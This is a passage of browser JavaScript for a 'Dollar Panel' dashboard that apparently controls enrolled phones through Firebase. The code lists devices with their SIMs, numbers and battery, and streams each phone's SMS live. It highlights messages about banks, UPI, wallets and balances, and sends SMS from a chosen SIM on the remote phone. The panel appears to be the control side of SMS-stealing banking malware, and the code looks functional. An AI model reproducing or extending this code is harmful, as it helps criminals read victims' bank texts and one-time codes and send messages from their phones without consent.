      setLiveStatus("connecting", "Syncing");
      startClientsPolling();
      return;
    }

    let stream;
    try {
      stream = new EventSource(fbUrl(state, "clients"));
    } catch (error) {
      clientsStream = null;
      setLiveStatus("connecting", "Syncing");
      startClientsPolling();
      return;
    }

    clientsStream = stream;

    stream.onopen = function () {
      if (clientsStream !== stream) return;
      clientsStreamOpen = true;
      stopClientsPolling();
      setLiveStatus("live", "Live");
    };

    stream.addEventListener("put", function (event) {
      if (clientsStream !== stream) return;
      let payload;
      try { payload = JSON.parse(event.data); } catch (error) { return; }
      applyClientsEvent("put", payload);
    });

    stream.addEventListener("patch", function (event) {
      if (clientsStream !== stream) return;
      let payload;
      try { payload = JSON.parse(event.data); } catch (error) { return; }
      applyClientsEvent("patch", payload);
    });

    stream.onerror = function () {
      if (clientsStream !== stream) return;
      clientsStreamOpen = false;
      setLiveStatus("warn", "Reconnecting");
      startClientsPolling();
    };
  }

  function syncFromClients(animateList) {
    const selectedBefore = state.selectedId;
    const devices = buildDevices(state.rawClients);
    state.devices = devices;

    const signature = deviceSignature(devices);
    if (signature !== state.devicesSig) {
      state.devicesSig = signature;
      renderStats();
      renderList(Boolean(animateList));

      if (selectedBefore) {
        const selected = deviceById(selectedBefore);
        if (selected) {
          updateDetailDynamic(selected);
          updateSendStatusUI();
        } else {
          closeDetail();
        }
      }
    }
  }

  async function refreshDevices() {
    if (els.refreshBtn.disabled || !state.connected) return;
    els.refreshBtn.disabled = true;
    els.refreshBtn.classList.remove("is-spinning");
    void els.refreshBtn.offsetWidth;
    els.refreshBtn.classList.add("is-spinning");

    const selectedKey = state.selectedId;

    try {
      const response = await fbRequest(state, "clients", { cache: "no-store", timeout: 12000 });
      const data = await readJson(response);
      if (!state.connected) return;
      state.rawClients = isObject(data) ? data : {};
      syncFromClients(false);

      if (selectedKey && state.selectedId === selectedKey) {
        try {
          const msgResponse = await fbRequest(state, "messages/" + encodeURIComponent(selectedKey), {
            cache: "no-store",
            timeout: 15000
          });
          const msgData = await readJson(msgResponse);
          if (state.selectedId === selectedKey) {
            state.rawMessages = isObject(msgData) ? msgData : {};
            state.messagesLoading = false;
            state.messagesError = "";
            renderMessages();
          }
        } catch (error) {
          /* The message stream can still recover by itself. */
        }
      }

      showToast("Device list updated");
    } catch (error) {
      showToast("Could not refresh. " + friendlyError(error), "error");
    } finally {
      els.refreshBtn.disabled = false;
    }
  }

  /* ---------- Messages realtime: EventSource with polling fallback ---------- */

  function closeMessageStream() {
    if (msgStream) {
      const old = msgStream;
      msgStream = null;
      old.close();
    }
    if (msgPoll) {
      window.clearInterval(msgPoll);
      msgPoll = null;
    }
  }

  function closeRealtime() {
    if (clientsStream) {
      const old = clientsStream;
      clientsStream = null;
      old.close();
    }
    clientsStreamOpen = false;
    stopClientsPolling();
    closeMessageStream();
  }

  function openMessagesFor(key) {
    closeMessageStream();
    state.rawMessages = {};
    state.messagesFor = key;
    state.messagesLoading = true;
    state.messagesError = "";
    state.msgFilter = "all";
    state.msgQuery = "";
    state.msgLimit = 20;
    state.newMessageIds = new Set();
    state.expandedMsgKeys = new Set();
    state.msgLive = "connecting";

    renderMessages();
    updateMsgLiveUI();

    if (typeof EventSource === "undefined") {
      startMessagesPolling(key);
      return;
    }

    let stream;
    try {
      stream = new EventSource(fbUrl(state, "messages/" + encodeURIComponent(key)));
    } catch (error) {
      startMessagesPolling(key);
      return;
    }

    msgStream = stream;

    stream.onopen = function () {
      if (msgStream !== stream || state.selectedId !== key) return;
      state.msgLive = "live";
      updateMsgLiveUI();
    };

    stream.addEventListener("put", function (event) {
      if (msgStream !== stream || state.selectedId !== key) return;
      let payload;
      try { payload = JSON.parse(event.data); } catch (error) { return; }
      applyMessagesEvent("put", payload, key);
    });

    stream.addEventListener("patch", function (event) {
      if (msgStream !== stream || state.selectedId !== key) return;
      let payload;
      try { payload = JSON.parse(event.data); } catch (error) { return; }
      applyMessagesEvent("patch", payload, key);
    });

    stream.onerror = function () {
      if (msgStream !== stream || state.selectedId !== key) return;
      state.msgLive = "warn";
      updateMsgLiveUI();
      startMessagesPolling(key);
    };
  }

  function applyMessagesEvent(type, payload, key) {
    if (!isObject(payload)) return;
    const beforeKeys = new Set(Object.keys(state.rawMessages));
    const path = typeof payload.path === "string" ? payload.path : "/";
    const data = payload.data;

    if (type === "put") {
      if (path === "/") {
        state.rawMessages = isObject(data) ? data : {};
      } else {
        setByPath(state.rawMessages, path, data === undefined ? null : data);
      }
    } else {
      applyPatch(state.rawMessages, path, data);
    }

    state.messagesLoading = false;
    state.messagesError = "";
    state.msgLive = "live";

    if (type === "patch") {
      const added = Object.keys(state.rawMessages).filter(function (messageKey) {
        return !beforeKeys.has(messageKey);
      });
      state.newMessageIds = new Set(added.slice(0, 5));
    }

    renderMessages();
    updateMsgLiveUI();
  }

  function startMessagesPolling(key) {
    if (msgPoll) return;
    const tick = async function () {
      if (state.selectedId !== key || state.messagesFor !== key) return;
      try {
        const response = await fbRequest(state, "messages/" + encodeURIComponent(key), {
          cache: "no-store",
          timeout: 15000
        });
        const data = await readJson(response);
        if (state.selectedId !== key) return;

        const beforeKeys = new Set(Object.keys(state.rawMessages));
        state.rawMessages = isObject(data) ? data : {};
        state.messagesLoading = false;
        state.messagesError = "";
        if (!msgStream) state.msgLive = "live";

        const added = Object.keys(state.rawMessages).filter(function (messageKey) {
          return !beforeKeys.has(messageKey);
        });
        state.newMessageIds = new Set(added.slice(0, 5));

        renderMessages();
        updateMsgLiveUI();
      } catch (error) {
        if (state.selectedId !== key) return;
        state.messagesLoading = false;
        if (!Object.keys(state.rawMessages).length) {
          state.messagesError = friendlyError(error);
          state.msgLive = "error";
        }
        renderMessages();
        updateMsgLiveUI();
      }
    };
    msgPoll = window.setInterval(tick, 3000);
    tick();
  }

  function sortedMessages() {
    return Object.keys(state.rawMessages)
      .map(function (key) {
        const message = state.rawMessages[key];
        if (!isObject(message)) return null;
        return Object.assign({ key: key }, message);
      })
      .filter(function (message) {
        return Boolean(message) && (message.type === "incoming" || message.type === "outgoing");
      })
      .sort(function (a, b) {
        const aId = Number(a.id);
        const bId = Number(b.id);
        if (Number.isFinite(aId) && Number.isFinite(bId) && aId !== bId) return bId - aId;
        return parseFirebaseDate(b.dateTime) - parseFirebaseDate(a.dateTime);
      });
  }

  function filteredMessages(list) {
    const query = state.msgQuery.trim().toLowerCase();
    return list.filter(function (message) {
      if (state.msgFilter !== "all" && message.type !== state.msgFilter) return false;
      if (!query) return true;
      const haystack = [message.message, message.sender, message.dateTime].join(" ").toLowerCase();
      return haystack.includes(query);
    });
  }

  function updateMsgLiveUI() {
    const live = document.getElementById("msgLive");
    const label = document.getElementById("msgLiveLabel");
    if (!live || !label) return;
    live.classList.remove("is-live", "is-warn", "is-error");
    if (state.msgLive === "live") {
      live.classList.add("is-live");
      label.textContent = "Live";
    } else if (state.msgLive === "warn") {
      live.classList.add("is-warn");
      label.textContent = "Reconnecting";
    } else if (state.msgLive === "error") {
      live.classList.add("is-error");
      label.textContent = "Offline";
    } else {
      live.classList.add("is-warn");
      label.textContent = "Connecting";
    }
  }

  function isBankMessage(message) {
    const text = String(message.message == null ? "" : message.message).toLowerCase();
    const sender = String(message.sender == null ? "" : message.sender).toLowerCase();
    const bankKeywords = [
      "debited", "credited", "upi", "account", "a/c", "sbi", "hdfc",
      "icici", "axis", "bank", "transaction", "refno", "ref no", "ifsc",
      "balance", "neft", "imps", "rtgs", "wallet", "paytm", "phonepe",
      "gpay", "google pay", "credit card", "debit card", "atm", "withdrawal",
      "deposit", "emi", "loan", "fd ", "rd ", "interest"
    ];
    const haystack = text + " " + sender;
    return bankKeywords.some(function (kw) {
      return haystack.includes(kw);
    });
  }

  function messageMarkup(message, device) {
    const outgoing = message.type === "outgoing";
    const text = String(message.message == null ? "" : message.message);
    const rawSender = String(message.sender == null ? "" : message.sender).trim();
    const senderLabel = formatPhone(rawSender) || rawSender || "Unknown";
    const expanded = state.expandedMsgKeys.has(message.key);
    const isLong = text.length > 260 || text.split("\n").length > 8;
    const meta = outgoing
      ? ["To " + senderLabel, String(message.dateTime || "")]
      : ["From " + senderLabel, String(message.dateTime || "")];

    return (
      '<article class="message-item ' +
      (outgoing ? "outgoing" : "incoming") +
      (state.newMessageIds.has(message.key) ? " is-new" : "") +
      (isBankMessage(message) ? " is-bank" : "") +
      '">' +
      '<span class="msg-icon">' +
      (outgoing ? ICONS.arrowUp : ICONS.arrowDown) +
      "</span>" +
      '<div class="msg-body">' +
      '<p class="msg-text' +
      (isLong && !expanded ? " is-clamped" : "") +
      '">' +
      escapeHTML(text) +
      "</p>" +
      (isLong
        ? '<button class="msg-expand" type="button" data-msg-key="' +
          escapeHTML(message.key) +
          '" aria-expanded="' +
          (expanded ? "true" : "false") +
          '">' +
          (expanded ? "Show less" : "Show full message") +
          "</button>"
        : "") +
      '<p class="msg-meta">' +
      (outgoing ? '<span class="msg-tag">Sent</span>' : '<span class="msg-tag">Received</span>') +
      meta
        .filter(Boolean)
        .map(function (part) {
          return "<span>" + escapeHTML(part) + "</span>";
        })
        .join("") +
      "</p>" +
      "</div>" +
      "</article>"
    );
  }

  function renderMessages() {
    const listEl = document.getElementById("messageList");
    const countEl = document.getElementById("msgCount");
    const moreBtn = document.getElementById("msgMoreBtn");
    const live = document.getElementById("msgLive");
    if (!listEl || !countEl || !moreBtn) return;

    updateMsgLiveUI();

    if (state.messagesLoading && !Object.keys(state.rawMessages).length) {
      listEl.innerHTML =
        '<div class="message-empty is-loading"><span class="mini-spinner" aria-hidden="true"></span><span>Loading messages from Firebase…</span></div>';
      countEl.textContent = "Loading…";
      moreBtn.hidden = true;
      return;
    }

    if (state.messagesError && !Object.keys(state.rawMessages).length) {
      listEl.innerHTML =
        '<div class="message-empty is-error">' +
        ICONS.inbox +
        "<span>" +
        escapeHTML(state.messagesError) +
        '</span><button class="soft-btn" id="retryMsgsBtn" type="button">Try again</button></div>';
      countEl.textContent = "Not loaded";
      moreBtn.hidden = true;
      return;
    }

    const all = sortedMessages();
    const filtered = filteredMessages(all);
    const shown = filtered.slice(0, state.msgLimit);
    const device = deviceById(state.selectedId || "");

    if (!shown.length) {
      if (!all.length) {
        listEl.innerHTML =
          '<div class="message-empty">' +
          ICONS.inbox +
          "<span>No messages on this device yet. New messages will show here as they arrive.</span></div>";
      } else {
        listEl.innerHTML =
          '<div class="message-empty">' +
          ICONS.inbox +
          "<span>No messages match this search or filter.</span></div>";
      }
    } else {
      listEl.innerHTML = shown
        .map(function (message) {
          return messageMarkup(message, device);
        })
        .join("");
    }

    if (all.length) {
      countEl.textContent = filtered.length === all.length ? all.length + " total" : filtered.length + " of " + all.length;
    } else {
      countEl.textContent = "None yet";
    }

    moreBtn.hidden = filtered.length <= state.msgLimit;
    if (!moreBtn.hidden) {
      moreBtn.textContent = "Show older messages (" + (filtered.length - state.msgLimit) + " more)";
    }

    if (live) {
      /* The header lives in the same section; updateMsgLiveUI already set it. */
    }
  }

  /* ---------- Device list rendering ---------- */

  function renderStats() {
    const total = state.devices.length;
    const online = state.devices.filter(function (device) { return device.online; }).length;
    const offline = total - online;

    els.statTotal.textContent = String(total);
    els.statOnline.textContent = String(online);
    els.statOffline.textContent = String(offline);
    els.countAll.textContent = String(total);
    els.countOnline.textContent = String(online);
    els.countOffline.textContent = String(offline);
  }

  function cardMarkup(device) {
    const selected = device.key === state.selectedId;
    const phone = device.phone ? phoneDisplay(device.phone) : "No number saved";
    return (
      '<button class="device-card' +
      (selected ? " is-selected" : "") +
      '" type="button" data-device-key="' +
      escapeHTML(device.key) +
      '" aria-label="' +
      escapeHTML(
        device.name +
          ", " +
          phone +
          ", " +
          (device.online ? "online" : "offline") +
          ", " +
          (device.joined || "joined date unknown") +
          ". Open details and messages."
      ) +
      '"' +
      (selected ? ' aria-current="true"' : "") +
      ">" +
      '<span class="device-avatar">' +
      ICONS.phone +
      "</span>" +
      '<span class="device-body">' +
      '<span class="device-row">' +
      '<span class="device-name">' +
      escapeHTML(device.name) +
      "</span>" +
      statusPill(device.online) +
      "</span>" +
      '<span class="device-phone' +
      (device.phone ? "" : " is-empty") +
      '">' +
      escapeHTML(phone) +
      "</span>" +
      '<span class="device-meta">' +
      batteryMarkup(device.battery, false) +
      '<span class="meta-item">' +
      ICONS.clock +
      "<span>" +
      escapeHTML(device.joined || "Date unknown") +
      "</span>" +
      "</span>" +
      "</span>" +
      "</span>" +
      '<span class="card-chevron">' +
      ICONS.chevronRight +
      "</span>" +
      "</button>"
    );
  }

  function renderList(animate) {
    if (!state.connected) return;
    const filtered = getFilteredDevices();
    const titles = { all: "All devices", online: "Online devices", offline: "Offline devices" };
    els.listTitle.textContent = titles[state.filter] || titles.all;
    els.resultCount.textContent = filtered.length + (filtered.length === 1 ? " device" : " devices");
    els.searchInput.value = state.query;
    els.clearSearch.hidden = state.query.length === 0;

    document.querySelectorAll(".filter-btn").forEach(function (button) {
      const active = button.getAttribute("data-filter") === state.filter;
      button.classList.toggle("is-active", active);
      button.setAttribute("aria-pressed", active ? "true" : "false");
    });

    els.deviceList.classList.toggle("is-static", !animate);

    els.deviceList.innerHTML = filtered
      .map(function (device, index) {
        const html = cardMarkup(device);
        if (!animate) return html;
        return html.replace(
          'class="device-card',
          'style="animation-delay:' + Math.min(index * 16, 120) + 'ms" class="device-card'
        );
      })
      .join("");

    els.deviceList.hidden = filtered.length === 0;
    els.emptyList.hidden = filtered.length !== 0;

    if (filtered.length === 0) {
      const query = state.query.trim();
      if (query) {
        els.emptyTitle.textContent = "No matches for “" + query + "”";
        els.emptyText.textContent = "Check the spelling or try a different status filter.";
        els.resetFilters.textContent = "Clear search and show all";
      } else if (state.filter === "online") {
        els.emptyTitle.textContent = "No devices are online";
        els.emptyText.textContent = "No device is connected right now. This list updates by itself when one comes online.";
        els.resetFilters.textContent = "Show all devices";
      } else if (state.filter === "offline") {
        els.emptyTitle.textContent = "Every device is online";
        els.emptyText.textContent = "There are no offline devices right now.";
        els.resetFilters.textContent = "Show all devices";
      } else {
        els.emptyTitle.textContent = "No devices yet";
        els.emptyText.textContent = "No clients were found at /clients in this Firebase database.";
        els.resetFilters.textContent = "Show all devices";
      }
    }
  }

  /* ---------- Device detail and composer rendering ---------- */

  function simDetailText(sim) {
    if (!sim) return "Not available";
    if (!sim.usable) return "No service";
    const number = formatPhone(sim.phone);
    return [sim.carrier, number || "Number unknown"].filter(Boolean).join(" · ");
  }

  function simOptionMarkup(device, slot) {
    const sim = simFor(device, slot);
    const usable = Boolean(sim && sim.usable);
    const pressed = usable && String(state.sim) === String(slot);
    return (
      '<button class="sim-option" type="button" aria-pressed="' +
      (pressed ? "true" : "false") +
      '" data-sim="' +
      slot +
      '"' +
      (usable ? "" : " disabled") +
      ">" +
      '<span class="sim-name">' +
      ICONS.sim +
      "SIM " +
      (Number(slot) + 1) +
      "</span>" +
      '<span class="sim-detail">' +
      escapeHTML(simDetailText(sim)) +
      "</span>" +
      "</button>"
    );
  }

  function infoItem(icon, label, value, extraClass, isHTML) {
    const content = isHTML ? value : escapeHTML(value);
    const bare = String(value);
    return (
      '<div class="info-item' +
      (extraClass ? " " + extraClass : "") +
      '">' +
      '<span class="info-icon">' +
      icon +
      "</span>" +
      '<span class="info-copy">' +
      '<span class="info-label">' +
      escapeHTML(label) +
      "</span>" +
      '<span class="info-value' +
      (bare === "Not available" || bare === "—" || bare === "No number saved" ? " is-empty" : "") +
      '">' +
      content +
      "</span>" +
      "</span>" +
      "</div>"
    );
  }

  function simInfoValue(sim) {
    if (!sim) return "Not available";
    if (!sim.usable) return escapeHTML(sim.carrier || "No service") + " <small>· No service</small>";
    return (
      escapeHTML(formatPhone(sim.phone) || "Number unknown") +
      " <small>· " +
      escapeHTML(sim.carrier || "SIM") +
      "</small>"
    );
  }

  function infoHTML(device) {
    return (
      infoItem(ICONS.phone, "Phone", device.phone ? phoneDisplay(device.phone) : "No number saved") +
      infoItem(ICONS.signal, "Battery", batteryMarkup(device.battery, true), "", true) +
      infoItem(ICONS.clock, "Added on", device.joined || "—") +
      infoItem(ICONS.sim, "SIM 1", simInfoValue(device.sims["0"]), "wide", true) +
      infoItem(ICONS.sim, "SIM 2", simInfoValue(device.sims["1"]), "wide", true)
    );
  }

  function detailHTML(device) {
    ensureValidSim(device);
    const canSend = hasUsableSim(device);

    return (
      '<div class="detail-top">' +
      '<button class="back-btn" id="backBtn" type="button" aria-label="Back to all devices">' +
      ICONS.chevronLeft +
      "<span>All devices</span>" +
      "</button>" +
      '<p class="detail-kicker">Device details</p>' +
      '<span id="detailStatus">' +
      statusPill(device.online) +
      "</span>" +
      "</div>" +
      '<div class="device-hero">' +
      '<span class="hero-avatar">' +
      ICONS.phone +
      "</span>" +
      '<div class="hero-text">' +
      '<h2 id="heroName">' +
      escapeHTML(device.name) +
      "</h2>" +
      '<p class="hero-phone" id="heroPhone">' +
      escapeHTML(device.phone ? phoneDisplay(device.phone) : "No number saved") +
      "</p>" +
      "</div>" +
      "</div>" +
      '<div class="info-grid" id="infoGrid" aria-label="Device information">' +
      infoHTML(device) +
      "</div>" +
      '<section class="composer" aria-labelledby="composerTitle">' +
      '<div class="composer-head">' +
      '<span class="composer-icon">' +
      ICONS.message +
      "</span>" +
      "<div>" +
      '<h3 id="composerTitle">Send a message</h3>' +
      "<p>Send an SMS with Dollar Panel.</p>" +
      "</div>" +
      "</div>" +
      '<form class="send-form" id="sendForm" novalidate>' +
      '<div class="field">' +
      '<div class="label-row">' +
      '<label for="recipientInput">Recipient number</label>' +
      '<button class="text-btn" id="useDeviceNumber" type="button">Use device number</button>' +
      "</div>" +
      '<input class="input-control" id="recipientInput" name="recipient" type="tel" inputmode="tel" autocomplete="tel" placeholder="Enter phone number" value="' +
      escapeHTML(state.recipient) +
      '" aria-describedby="recipientError" />' +
      '<p class="field-error" id="recipientError" hidden>Enter a valid phone number with 10 to 15 digits.</p>' +
      "</div>" +
      '<fieldset class="sim-fieldset">' +
      "<legend>Send with</legend>" +
      '<div class="sim-options" id="simOptions" role="group" aria-label="SIM to send the message with">' +
      simOptionMarkup(device, 0) +
      simOptionMarkup(device, 1) +
      "</div>" +
      '<p class="field-error" id="simError" hidden>This device has no SIM that can send a message.</p>' +
      "</fieldset>" +
      '<div class="field">' +
      '<div class="label-row">' +
      '<label for="messageInput">Message</label>' +
      '<span class="char-count" id="charCount" aria-live="polite">0 / 160</span>' +
      "</div>" +
      '<textarea class="message-control" id="messageInput" name="message" rows="3" maxlength="480" placeholder="Type your message…" aria-describedby="messageError">' +
      escapeHTML(state.draft) +
      "</textarea>" +
      '<p class="field-error" id="messageError" hidden>Write a message before sending.</p>' +
      "</div>" +
      '<button class="send-btn" id="sendBtn" type="submit"' +
      (state.sending || !canSend ? " disabled" : "") +
      ">" +
      '<span class="send-label">' +
      (state.sending ? "Sending…" : "Send message") +
      "</span>" +
      ICONS.send +
      "</button>" +
      '<div class="send-status" id="sendStatus" role="status" aria-live="polite" hidden></div>' +
      '<p class="composer-note">' +
      ICONS.info +
      "<span>The message is sent by this device through its SIM. Keep this page open to see the result live.</span>" +
      "</p>" +
      "</form>" +
      "</section>" +
      '<section class="recent-section messages-section" aria-labelledby="messagesTitle">' +
      '<div class="recent-head messages-head">' +
      '<div class="messages-heading">' +
      '<h3 id="messagesTitle">Messages</h3>' +
      '<span class="msg-brand">Dollar Panel</span>' +
      '<span class="msg-live" id="msgLive"><span class="msg-live-dot" aria-hidden="true"></span><span id="msgLiveLabel">Connecting</span></span>' +
      "</div>" +
      '<span class="recent-count" id="msgCount">—</span>' +
      "</div>" +
      '<div class="msg-toolbar">' +
      '<label class="msg-search" for="msgSearch">' +
      ICONS.search +
      '<input id="msgSearch" type="search" placeholder="Search messages" autocomplete="off" spellcheck="false" />' +
      "</label>" +
      '<div class="msg-filters" role="group" aria-label="Filter messages">' +
      '<button type="button" class="msg-filter is-active" data-msg-filter="all" aria-pressed="true">All</button>' +
      '<button type="button" class="msg-filter" data-msg-filter="incoming" aria-pressed="false">In</button>' +
      '<button type="button" class="msg-filter" data-msg-filter="outgoing" aria-pressed="false">Out</button>' +
      "</div>" +
      "</div>" +
      '<div class="message-list" id="messageList" aria-live="polite"></div>' +
      '<button class="more-btn" id="msgMoreBtn" type="button" hidden>Show older messages</button>' +
      "</section>"
    );
  }

  function updateDetailDynamic(device) {
    if (!device) return;
    ensureValidSim(device);

    const status = document.getElementById("detailStatus");
    if (status) status.innerHTML = statusPill(device.online);

    const name = document.getElementById("heroName");
    if (name) name.textContent = device.name;

    const phone = document.getElementById("heroPhone");
    if (phone) phone.textContent = device.phone ? phoneDisplay(device.phone) : "No number saved";

    const info = document.getElementById("infoGrid");
    if (info) info.innerHTML = infoHTML(device);

    const sims = document.getElementById("simOptions");
    if (sims) sims.innerHTML = simOptionMarkup(device, 0) + simOptionMarkup(device, 1);

    const simError = document.getElementById("simError");
    if (simError && hasUsableSim(device)) simError.hidden = true;

    updateSendButtonState(device);
  }

  function updateSendButtonState(device) {
    const button = document.getElementById("sendBtn");
    if (!button) return;
    const label = button.querySelector(".send-label");
    const canSend = hasUsableSim(device);
    button.disabled = state.sending || !canSend;
    button.classList.toggle("is-loading", state.sending);
    if (state.sending) button.setAttribute("aria-busy", "true");
    else button.removeAttribute("aria-busy");
    if (label) label.textContent = state.sending ? "Sending…" : "Send message";
  }

  function renderDetail() {
    const device = deviceById(state.selectedId || "");
    if (!device) {
      els.detailEmpty.hidden = false;
      els.detailContent.hidden = true;
      els.detailContent.innerHTML = "";
      return;
    }

    els.detailEmpty.hidden = true;
    els.detailContent.hidden = false;
    els.detailContent.innerHTML = detailHTML(device);
    bindDetailEvents(device);
    renderMessages();
    updateSendStatusUI();
  }

  function clearFieldError(input, errorEl) {
    if (!input || !errorEl) return;
    input.removeAttribute("aria-invalid");
    errorEl.hidden = true;
  }

  function showFieldError(input, errorEl) {
    if (!input || !errorEl) return;
    input.setAttribute("aria-invalid", "true");
    errorEl.hidden = false;
  }

  function updateCounter() {
    const counter = document.getElementById("charCount");
    if (!counter) return;
    const length = state.draft.length;
    if (length <= 160) {
      counter.textContent = length + " / 160";
      counter.classList.remove("is-over");
    } else {
      const parts = Math.ceil(length / 160);
      counter.textContent = length + " / 160 · " + parts + " parts";
      counter.classList.add("is-over");
    }
  }

  function bindDetailEvents(device) {
    const backBtn = document.getElementById("backBtn");
    const form = document.getElementById("sendForm");
    const recipientInput = document.getElementById("recipientInput");
    const recipientError = document.getElementById("recipientError");
    const messageInput = document.getElementById("messageInput");
    const messageError = document.getElementById("messageError");
    const useDeviceNumber = document.getElementById("useDeviceNumber");
    const simOptions = document.getElementById("simOptions");
    const simError = document.getElementById("simError");
    const msgSearch = document.getElementById("msgSearch");
    const msgMoreBtn = document.getElementById("msgMoreBtn");
    const messageList = document.getElementById("messageList");

    if (backBtn) {
      backBtn.addEventListener("click", function () {
        if (history.state && history.state.device) history.back();
        else closeDetail();
      });
    }

    if (recipientInput) {
      recipientInput.addEventListener("input", function () {
        state.recipient = recipientInput.value;
        clearFieldError(recipientInput, recipientError);
      });
    }

    if (messageInput) {
      messageInput.addEventListener("input", function () {
        state.draft = messageInput.value;
        clearFieldError(messageInput, messageError);
        updateCounter();
      });
    }

    if (useDeviceNumber) {
      useDeviceNumber.addEventListener("click", function () {
        if (!device.phone) {
          showToast("This device has no saved number.", "error");
          return;
        }
        state.recipient = phoneDisplay(device.phone);
        if (recipientInput) {
          recipientInput.value = state.recipient;
          clearFieldError(recipientInput, recipientError);
          recipientInput.focus();
          recipientInput.setSelectionRange(recipientInput.value.length, recipientInput.value.length);
        }
      });
    }

    if (simOptions) {
      simOptions.addEventListener("click", function (event) {
        const button = event.target.closest(".sim-option");
        if (!button || button.disabled || state.sending) return;
        const slot = button.getAttribute("data-sim");
        if (!simUsable(device, slot)) {
          if (simError) simError.hidden = false;
          return;
        }
        state.sim = slot;
        simOptions.querySelectorAll(".sim-option").forEach(function (other) {
          other.setAttribute("aria-pressed", other === button ? "true" : "false");
        });
        if (simError) simError.hidden = true;
        updateSendButtonState(device);
      });
    }

    if (form) {
      form.addEventListener("submit", function (event) {
        event.preventDefault();
        handleSend(device, recipientInput, recipientError, messageInput, messageError, simError);
      });
    }

    if (msgSearch) {
      msgSearch.addEventListener("input", function () {
        state.msgQuery = msgSearch.value;
        state.msgLimit = 20;
        renderMessages();
      });
      msgSearch.addEventListener("keydown", function (event) {
        if (event.key === "Escape" && state.msgQuery) {
          event.preventDefault();
          state.msgQuery = "";
          msgSearch.value = "";
          state.msgLimit = 20;
          renderMessages();
        }
      });
    }

    document.querySelectorAll(".msg-filter").forEach(function (button) {
      button.addEventListener("click", function () {
        state.msgFilter = button.getAttribute("data-msg-filter") || "all";
        state.msgLimit = 20;
        document.querySelectorAll(".msg-filter").forEach(function (other) {
          const active = other === button;
          other.classList.toggle("is-active", active);
          other.setAttribute("aria-pressed", active ? "true" : "false");
        });
        renderMessages();
      });
    });

    if (msgMoreBtn) {
      msgMoreBtn.addEventListener("click", function () {
        state.msgLimit += 20;
        renderMessages();
      });
    }

    if (messageList) {
      messageList.addEventListener("click", function (event) {
        const retry = event.target.closest("#retryMsgsBtn");
        if (retry && state.selectedId) {
          state.rawMessages = {};
          state.messagesLoading = true;
          state.messagesError = "";
          state.msgLive = "connecting";
          closeMessageStream();
          openMessagesFor(state.selectedId);
          return;
        }
        const expand = event.target.closest(".msg-expand");
        if (expand) {
          const key = expand.getAttribute("data-msg-key");
          if (state.expandedMsgKeys.has(key)) state.expandedMsgKeys.delete(key);
          else state.expandedMsgKeys.add(key);
          renderMessages();
        }
      });
    }
  }

  /* ---------- Send SMS through clients/<id>/webhookEvent/sendSms ---------- */

  function handleSend(device, recipientInput, recipientError, messageInput, messageError, simError) {
    if (state.sending) return;

    clearFieldError(recipientInput, recipientError);
    clearFieldError(messageInput, messageError);
    if (simError) simError.hidden = true;

    const normalized = normalizeRecipient(state.recipient);
    const text = state.draft.trim();
    const selectedSim = state.sim !== null ? simFor(device, state.sim) : null;
    let firstInvalid = null;

    if (!normalized) {
      showFieldError(recipientInput, recipientError);
      firstInvalid = recipientInput;
    }

    if (!text) {
      showFieldError(messageInput, messageError);
      firstInvalid = firstInvalid || messageInput;
    }

    if (!selectedSim || !selectedSim.usable) {
      if (simError) simError.hidden = false;
      firstInvalid = firstInvalid || document.querySelector(".sim-option:not(:disabled)");
      if (!firstInvalid) {
        showToast("This device has no SIM that can send a message.", "error");
        return;
      }
    }

    if (firstInvalid) {
      firstInvalid.focus();
      return;
    }

    const payload = {
      from: Number(state.sim),
      isSended: false,
      message: text,
      to: normalized
    };

    const simButtons = Array.from(document.querySelectorAll(".sim-option"));

    state.sending = true;
    updateSendButtonState(device);
    simButtons.forEach(function (button) {
      if (!button.disabled) {
        button.dataset.wasEnabled = "1";
        button.disabled = true;
      }
    });

    fbRequest(state, "clients/" + encodeURIComponent(device.key) + "/webhookEvent/sendSms", {
      method: "PUT",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
      timeout: 12000
    })
      .then(function () {
        state.sending = false;
        state.recipient = "";
        state.draft = "";
        if (recipientInput) {
          recipientInput.value = "";
          clearFieldError(recipientInput, recipientError);
        }
        if (messageInput) {
          messageInput.value = "";
          clearFieldError(messageInput, messageError);
        }
        updateCounter();
        updateSendButtonState(deviceById(device.key) || device);
        document.querySelectorAll(".sim-option").forEach(function (button) {
          if (button.dataset.wasEnabled) {
            button.disabled = false;
            delete button.dataset.wasEnabled;
          }
        });

        // Keep only a short "sent" notice. Do not keep or save a queued state.
        const notice = {
          deviceId: device.key,
          to: payload.to,
          status: "sent",
          sentAt: Date.now(),
          timers: []
        };

        const previous = state.commands.get(device.key);
        if (previous && Array.isArray(previous.timers)) {
          previous.timers.forEach(function (timer) { window.clearTimeout(timer); });
        }
        state.commands.set(device.key, notice);

        notice.timers.push(
          window.setTimeout(function () {
            if (state.commands.get(device.key) === notice && state.selectedId === device.key) {
              updateSendStatusUI();
            }
          }, 12200)
        );

        updateSendStatusUI();
        showToast("Message sent to " + device.name);
      })
      .catch(function (error) {
        state.sending = false;
        updateSendButtonState(deviceById(device.key) || device);
        document.querySelectorAll(".sim-option").forEach(function (button) {
          if (button.dataset.wasEnabled) {
            button.disabled = false;
            delete button.dataset.wasEnabled;
          }
        });
        showToast("Could not send. " + friendlyError(error), "error");
      });
  }

  function getCurrentCommand(deviceKey) {
    const command = state.commands.get(deviceKey);
    if (!command || command.status !== "sent") return null;
    if (command.sentAt && Date.now() - command.sentAt > 12000) return null;
    return command;
  }

  function updateSendStatusUI() {
    const el = document.getElementById("sendStatus");
    if (!el) return;
    const command = state.selectedId ? getCurrentCommand(state.selectedId) : null;

    if (!command) {
      el.hidden = true;
      el.className = "send-status";
      el.innerHTML = "";
      return;
    }

    el.hidden = false;
    el.className = "send-status is-sent";
    el.innerHTML =
      ICONS.check + "<span>Message sent to " + escapeHTML(formatPhone(command.to) || command.to) + ".</span>";
  }

  /* ---------- Navigation: list to detail ---------- */

  function openDevice(key, options) {
    const opts = options || {};
    const device = deviceById(key);
    if (!device) return;

    state.selectedId = key;
    state.sim = null;
    ensureValidSim(device);
    state.recipient = "";
    state.draft = "";
    state.sending = false;
    state.msgQuery = "";
    state.msgFilter = "all";
    state.msgLimit = 20;
    state.messagesLoading = true;

    renderList(false);
    renderDetail();

    els.app.classList.add("detail-open");
    if (MOBILE_QUERY.matches) els.detailPanel.scrollTop = 0;
    updateBodyLock();

    if (opts.push !== false && MOBILE_QUERY.matches) {
      history.pushState({ device: key }, "", "#device=" + encodeURIComponent(key));
    }

    openMessagesFor(key);
  }

  function closeDetailVisual() {
    closeMessageStream();
    els.app.classList.remove("detail-open");
